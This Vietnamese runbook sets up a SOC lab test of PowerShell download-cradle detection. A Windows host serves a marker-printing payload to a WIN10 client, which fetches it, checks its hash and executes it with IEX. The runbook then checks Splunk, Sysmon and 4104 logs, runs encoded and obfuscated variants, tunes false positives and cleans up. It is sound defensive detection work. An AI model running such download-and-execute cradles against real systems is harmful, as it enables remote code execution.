# Download cradle: quy trình kiểm chứng hiện hành

Trạng thái: **Đã xác nhận một ca dương tính** qua output/ảnh người vận hành ngày 04/11/2026. Preflight tải/hash đạt; Execute 23:34:44–23:34:45 UTC+07 in marker/hostname. SPL hiện tại khớp 1 Sysmon 1 và 1 PowerShell 4104 trong cửa sổ 23:34:30–23:35:15. Hồi quy/benign và replay ứng viên đã được xác nhận trong phạm vi bốn mẫu; xem docs/evaluation.md. Payload `payloads/sample_payload.ps1` chỉ in `SOC_LAB_DOWNLOAD_CRADLE_V1` rồi chạy `hostname.exe`. Mapping T1059.001 (PowerShell), T1105 (chuyển script vào máy lab); không phải credential access/persistence.

## 1. Chuẩn bị file và HTTP — Windows host

Repo host: `D:\project1\cybersecurity-ai-soc-lab`. Copy cả thư mục `attacks` vào Desktop của WIN10 để có cấu trúc `C:\Users\Administrator\Desktop\attacks\powershell\run.ps1` và `attacks\_common.ps1`. Giữ nguyên bytes payload khi copy, vì SHA256 phải giống server. Không copy riêng mỗi run.ps1. Lệnh WIN10 dưới đây dùng đường dẫn này.

Server chạy trên Windows host, không dựa vào việc cổng WSL NAT tự được forward. Chỉ bind 192.168.53.1:8080, chỉ chấp nhận WIN10 192.168.53.20 và GET /sample_payload.ps1. Không phục vụ toàn bộ repo, không ra Internet, từ chối redirect ở client. Server là ngoại lệ host có kiểm tra IP riêng, không dùng guard VM của _common.ps1.

Windows host, PowerShell quản trị — kiểm tra cổng trước; nếu có listener thì chọn dừng để xác minh chủ sở hữu, không ghi đè:

```powershell
Get-NetTCPConnection -State Listen -LocalPort 8080 -ErrorAction SilentlyContinue
```

Windows host, PowerShell quản trị — rule tạm giới hạn lab:

```powershell
New-NetFirewallRule -Name 'LAB-Cradle-HTTP-In' -DisplayName 'LAB cradle HTTP' -Direction Inbound -Action Allow -Protocol TCP -LocalPort 8080 -LocalAddress 192.168.53.1 -RemoteAddress 192.168.53.20 -Profile Any
```

Windows host, giữ cửa sổ này chạy server foreground:

```powershell
& 'D:\project1\cybersecurity-ai-soc-lab\attacks\powershell\serve-payload.ps1'
```

Nếu execution policy chặn, dùng quy trình chạy script hiện có của lab; không hạ policy toàn máy hoặc domain. Nếu lỗi HttpListener/URL ACL, gửi lỗi để kiểm tra; không mở wildcard URL reservation.

## 2. HTTP preflight — WIN10-CLIENT

PowerShell trên WIN10, trước tiên TCP:

```powershell
Test-NetConnection 192.168.53.1 -Port 8080
```

Sau đó tải, in nội dung và kiểm SHA256, **không IEX/không thực thi payload**:

```powershell
& 'C:\Users\Administrator\Desktop\attacks\powershell\run.ps1' -Variant download_cradle -CradlePhase Preflight -CradleUrl 'http://192.168.53.1:8080/sample_payload.ps1'
```

Gửi START/END, HTTP status bên server và run.json. Nếu hash/TCP/HTTP lỗi thì dừng, không Execute. Preflight vẫn tạo tiến trình/4104 liên quan nên phải dùng cửa sổ riêng khi đánh giá detection. Đừng gộp kết quả preflight và execution.

## 3. Thực thi — WIN10-CLIENT

```powershell
& 'C:\Users\Administrator\Desktop\attacks\powershell\run.ps1' -Variant download_cradle -CradlePhase Execute -CradleUrl 'http://192.168.53.1:8080/sample_payload.ps1'
```

Child dùng -Command rõ nội dung thay vì -EncodedCommand để không dựa riêng vào encoded flag. Child tải lại, từ chối redirect/proxy, kiểm hash bytes với payload đã đọc trong repo rồi mới IEX. URL chỉ cho phép đúng endpoint trên. Kỳ vọng output marker và WIN10-CLIENT; đây là kỳ vọng, không phải kết quả đã đo.

START/END UTC, host, URL, marker, SHA256, kết quả và evidence path nằm trong `attacks/logs/cradle-<run-id>/run.json`; stdout.log/stderr.log ở cùng thư mục khi Execute. Server log nằm `attacks/logs/http-<id>.log` trên host. Giữ log làm bằng chứng cục bộ, không commit log thô/bí mật.

## 4. Log gốc trước, detection sau — Splunk

Chọn thời gian đúng START/END, tính múi giờ UTC ↔ UTC+07 và chờ ingest. Chạy `splunk-config/queries/powershell_cradle_raw.spl` trước; tìm Sysmon 1 của child có IEX/URL, PowerShell 4104 chứa cradle và marker. Script block có thể chia nhiều phần: đối chiếu ScriptBlockId, MessageNumber/MessageTotal và _raw. Nếu không thấy, kiểm log cục bộ trước khi sửa SPL:

WIN10 PowerShell quản trị:

```powershell
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational';Id=4104;StartTime=(Get-Date).AddMinutes(-15)} -MaxEvents 30 | Select-Object TimeCreated,Id,Message
```

Sau đó chạy nguyên `powershell_suspicious.spl` trong cùng cửa sổ. Ghi riêng số dòng EventCode 1 và 4104, không coi mỗi dòng là một lượt attack. Sysmon 3 chỉ là bổ sung nếu cấu hình thu, không phải tiêu chí bắt buộc.

**Không sửa SPL hiện tại:** rule đã có IEX/invoke-expression ở cả hai nguồn. Chưa khẳng định kết quả trước khi chạy. Hồi quy để đo thực tế ở các cửa sổ riêng trên WIN10:

```powershell
& 'C:\Users\Administrator\Desktop\attacks\powershell\run.ps1' -Variant encoded_command
```

```powershell
& 'C:\Users\Administrator\Desktop\attacks\powershell\run.ps1' -Variant obfuscated
```

```powershell
& 'C:\Users\Administrator\Desktop\benign\run.ps1' -Variant admin_powershell
```

Biến thể obfuscated hiện vẫn dùng EncodedCommand, không phải bài bypass obfuscation đầy đủ. Benign -NoProfile có thể bị rule hiện tại bắt do `-nop`; ghi đúng FP quan sát được, không tự whitelist để ép đạt. Nếu cần đổi rule sau bằng chứng, giữ phiên bản cũ và chạy lại cả ba biến thể/benign.

## 5. Dọn dẹp

### Replay sau cảnh báo nhầm benign đã quan sát

Rule gốc đã FP với -NoProfile -Command Get-Date ngày 04/11/2026. Không ghi đè rule gốc. Ứng viên ở splunk-config/queries/powershell_suspicious_candidate.spl chỉ bỏ NoProfile đứng riêng. Ảnh powershell_regression_compare.spl người vận hành gửi 05/11/2026 đã xác nhận đủ bốn test_case: download 2 → 2, encoded 1 → 1, obfuscated 2 → 2, benign 1 → 0. Dữ liệu replay là ngày 04/11/2026; chưa phải đánh giá độc lập/FPR tổng quát. Không cần chạy lại attack cho vòng replay này. Xem docs/evaluation.md để biết trạng thái và chi tiết.

Windows host: Ctrl+C tại cửa sổ server, kiểm tra cổng 8080 đã ngừng. Không dừng tiến trình khác nếu còn listener.

```powershell
Remove-NetFirewallRule -Name 'LAB-Cradle-HTTP-In'
```

WIN10: xóa đúng file tải của Preflight sau khi lưu bằng chứng cần giữ, dùng path in ở START:

```powershell
Remove-Item -LiteralPath 'C:\Users\Administrator\Desktop\attacks\logs\cradle-<run-id>\downloaded-payload.ps1'
```

Thay `<run-id>` bằng ID thật. Payload gốc trong repo là fixture, không xóa. Không xóa Security/PowerShell logs hoặc toàn bộ lịch sử shell để dọn bài thử. Không tạo persistence.
